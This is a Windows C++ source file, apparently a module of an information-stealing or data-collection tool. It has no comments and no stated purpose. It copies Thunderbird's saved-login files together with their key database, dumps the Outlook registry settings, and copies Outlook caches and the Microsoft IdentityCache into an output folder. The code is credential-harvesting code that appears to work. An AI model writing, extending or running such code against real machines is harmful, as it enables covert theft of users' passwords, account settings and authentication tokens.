#include "email_clients.h"
#include "file_utils.h"

#include <windows.h>

#include <algorithm>
#include <cstring>
#include <cwctype>
#include <iterator>
#include <sstream>
#include <string>

namespace {

constexpr uint64_t kMaxFileBytes = 8ull * 1024ull * 1024ull;

std::wstring safe_name(std::wstring value) {
    for (wchar_t& ch : value) {
        if (ch == L'\\' || ch == L'/' || ch == L':' || ch == L' ') {
            ch = L'_';
        }
    }
    return value;
}

void copy_limited(const std::wstring& source,
                  const std::wstring& destination,
                  EmailClientStats& stats) {
    if (!file_exists(source)) return;
    const uint64_t size = file_size_bytes(source);
    if (size == 0 || size > kMaxFileBytes) return;
    if (copy_file_if_exists(source, destination)) ++stats.files;
}

void collect_thunderbird(const std::wstring& roaming,
                         const std::wstring& out_dir,
                         EmailClientStats& stats) {
    const std::wstring profiles =
        join_path(roaming, L"Thunderbird\\Profiles");
    WIN32_FIND_DATAW data = {};
    HANDLE find =
        FindFirstFileW(join_path(profiles, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return;
    do {
        if (!(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) ||
            data.cFileName[0] == L'.') {
            continue;
        }
        const std::wstring source = join_path(profiles, data.cFileName);
        const std::wstring destination = join_path(
            join_path(out_dir, L"email\\thunderbird"),
            safe_name(data.cFileName));
        const wchar_t* files[] = {
            L"prefs.js", L"logins.json", L"key4.db", L"cert9.db",
            L"signons.sqlite", L"abook.sqlite", L"history.sqlite",
            L"session.json", L"folderTree.json"
        };
        for (const wchar_t* file : files) {
            copy_limited(join_path(source, file),
                         join_path(destination, file), stats);
        }
        ++stats.thunderbird_profiles;
    } while (FindNextFileW(find, &data));
    FindClose(find);
}

size_t export_registry_tree(HKEY key, const std::wstring& path,
                            std::ostringstream& output, size_t depth) {
    if (depth > 5 || output.tellp() > 4 * 1024 * 1024) return 0;
    size_t count = 0;
    for (DWORD index = 0;; ++index) {
        wchar_t name[512] = {};
        DWORD name_length = std::size(name);
        BYTE data[8192] = {};
        DWORD data_size = sizeof(data);
        DWORD type = 0;
        const LONG result = RegEnumValueW(
            key, index, name, &name_length, nullptr, &type, data,
            &data_size);
        if (result == ERROR_NO_MORE_ITEMS) break;
        if (result != ERROR_SUCCESS) continue;
        if (type == REG_SZ || type == REG_EXPAND_SZ) {
            const std::wstring value(
                reinterpret_cast<const wchar_t*>(data),
                data_size / sizeof(wchar_t));
            output << narrow_utf8(path) << "\\" << narrow_utf8(name)
                   << "=" << narrow_utf8(value) << "\r\n";
            ++count;
        } else if (type == REG_DWORD && data_size >= sizeof(DWORD)) {
            DWORD value = 0;
            memcpy(&value, data, sizeof(value));
            output << narrow_utf8(path) << "\\" << narrow_utf8(name)
                   << "=" << value << "\r\n";
            ++count;
        }
    }

    for (DWORD index = 0;; ++index) {
        wchar_t child_name[512] = {};
        DWORD child_length = std::size(child_name);
        const LONG result = RegEnumKeyExW(
            key, index, child_name, &child_length, nullptr, nullptr,
            nullptr, nullptr);
        if (result == ERROR_NO_MORE_ITEMS) break;
        if (result != ERROR_SUCCESS) continue;
        HKEY child = nullptr;
        if (RegOpenKeyExW(key, child_name, 0, KEY_READ, &child) ==
            ERROR_SUCCESS) {
            count += export_registry_tree(
                child, path + L"\\" + child_name, output, depth + 1);
            RegCloseKey(child);
        }
    }
    return count;
}

void collect_outlook_registry(const std::wstring& out_dir,
                              EmailClientStats& stats) {
    HKEY root = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Office",
                      0, KEY_READ, &root) != ERROR_SUCCESS) {
        return;
    }
    std::ostringstream output;
    for (DWORD index = 0;; ++index) {
        wchar_t version[128] = {};
        DWORD length = std::size(version);
        const LONG result = RegEnumKeyExW(
            root, index, version, &length, nullptr, nullptr, nullptr,
            nullptr);
        if (result == ERROR_NO_MORE_ITEMS) break;
        if (result != ERROR_SUCCESS) continue;
        HKEY version_key = nullptr;
        if (RegOpenKeyExW(root, version, 0, KEY_READ, &version_key) !=
            ERROR_SUCCESS) {
            continue;
        }
        HKEY outlook = nullptr;
        if (RegOpenKeyExW(version_key, L"Outlook", 0, KEY_READ,
                          &outlook) == ERROR_SUCCESS) {
            const std::wstring path =
                std::wstring(L"Office\\") + version + L"\\Outlook";
            stats.outlook_entries += export_registry_tree(
                outlook, path, output, 0);
            RegCloseKey(outlook);
        }
        RegCloseKey(version_key);
    }
    RegCloseKey(root);
    if (stats.outlook_entries > 0) {
        write_utf8_file(
            join_path(join_path(out_dir, L"email"), L"outlook_registry.txt"),
            output.str());
    }
}

void collect_outlook_files(const std::wstring& roaming,
                           const std::wstring& local,
                           const std::wstring& out_dir,
                           EmailClientStats& stats) {
    const std::wstring destination =
        join_path(out_dir, L"email\\outlook");
    const std::wstring roam_cache =
        join_path(local, L"Microsoft\\Outlook\\RoamCache");
    if (directory_exists(roam_cache)) {
        stats.files += copy_directory(
            roam_cache, join_path(destination, L"RoamCache"));
    }

    const std::wstring outlook = join_path(roaming, L"Microsoft\\Outlook");
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(outlook, L"*").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            std::wstring name = data.cFileName;
            std::transform(name.begin(), name.end(), name.begin(),
                           [](wchar_t ch) {
                               return static_cast<wchar_t>(std::towlower(ch));
                           });
            const size_t dot = name.find_last_of(L'.');
            const std::wstring extension =
                dot == std::wstring::npos ? L"" : name.substr(dot);
            if (extension != L".xml" && extension != L".srs" &&
                extension != L".nk2" && extension != L".dat") {
                continue;
            }
            copy_limited(join_path(outlook, data.cFileName),
                         join_path(destination, data.cFileName), stats);
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }

    const std::wstring identity =
        join_path(local, L"Microsoft\\IdentityCache");
    if (directory_exists(identity)) {
        stats.files += copy_directory(
            identity, join_path(destination, L"IdentityCache"));
    }
}

}  // namespace

EmailClientStats collect_email_clients_from(
    const std::wstring& roaming,
    const std::wstring& local,
    const std::wstring& out_dir) {
    EmailClientStats stats;
    const std::wstring email_dir = join_path(out_dir, L"email");
    if (!ensure_directory(email_dir)) return stats;
    collect_thunderbird(roaming, out_dir, stats);
    collect_outlook_registry(out_dir, stats);
    collect_outlook_files(roaming, local, out_dir, stats);
    return stats;
}

EmailClientStats collect_email_clients(
    const std::wstring& out_dir) {
    return collect_email_clients_from(
        get_known_folder(CSIDL_APPDATA),
        get_known_folder(CSIDL_LOCAL_APPDATA), out_dir);
}
